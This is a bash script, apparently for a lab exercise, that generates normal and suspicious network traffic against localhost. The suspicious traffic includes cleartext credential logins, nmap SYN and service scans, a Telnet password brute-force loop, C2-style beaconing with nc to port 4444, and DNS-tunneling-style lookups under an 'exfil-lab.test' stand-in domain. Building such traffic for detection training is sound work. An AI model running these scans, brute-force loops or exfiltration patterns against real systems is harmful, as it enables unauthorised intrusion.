#!/bin/bash
# Generates a mix of normal and suspicious traffic in an isolated lab (localhost target only).
set +e
OUT="$(cd "$(dirname "$0")/.." && pwd)/output"; mkdir -p "$OUT"
echo "[*] Phase 1: normal user traffic (DNS + HTTPS)"
for d in pypi.org github.com files.pythonhosted.org registry.npmjs.org; do getent hosts $d >/dev/null; done
for u in https://pypi.org/simple/requests/ https://github.com https://registry.npmjs.org/express; do curl -s -o /dev/null -m 10 $u; done
dig +short example.com >/dev/null 2>&1; nslookup wikipedia.org >/dev/null 2>&1
sleep 3
echo "[*] Phase 2: cleartext protocols (HTTP login, FTP, Telnet)"
curl -s -o /dev/null http://127.0.0.1:8080/login
curl -s -o /dev/null -X POST -d "username=admin&password=Summer2026!" http://127.0.0.1:8080/login
printf 'USER student\r\nPASS letmein123\r\n' | nc -q1 127.0.0.1 21 >/dev/null
printf 'root\r\ntoor\r\n' | nc -q1 127.0.0.1 23 >/dev/null
sleep 3
echo "[*] Phase 3: reconnaissance - ICMP ping + TCP SYN port scan"
ping -c 4 127.0.0.1 >/dev/null
nmap -sS -T4 -p 1-1024,3306,4444,8080 127.0.0.1 -oN "$OUT"/nmap_scan.txt >/dev/null
nmap -sV -p 21,23,3306,4444,8080 127.0.0.1 -oN "$OUT"/nmap_service.txt >/dev/null
sleep 3
echo "[*] Phase 4: brute-force style repeated logins on Telnet"
for i in $(seq 1 25); do printf "admin\r\npass$i\r\n" | nc -q0 -w1 127.0.0.1 23 >/dev/null; done
sleep 2
echo "[*] Phase 5: C2-style beaconing to port 4444 every 2s"
for i in $(seq 1 15); do echo "beacon id=7f3a seq=$i" | nc -q0 -w1 127.0.0.1 4444 >/dev/null; sleep 2; done
echo "[*] Phase 6: DNS tunneling-style long random subdomains"
for i in $(seq 1 12); do s=$(head -c 30 /dev/urandom | base32 | tr -d '=' | tr 'A-Z' 'a-z'); nslookup -timeout=1 -retry=0 $s.exfil-lab.test >/dev/null 2>&1; done
echo "[*] done"
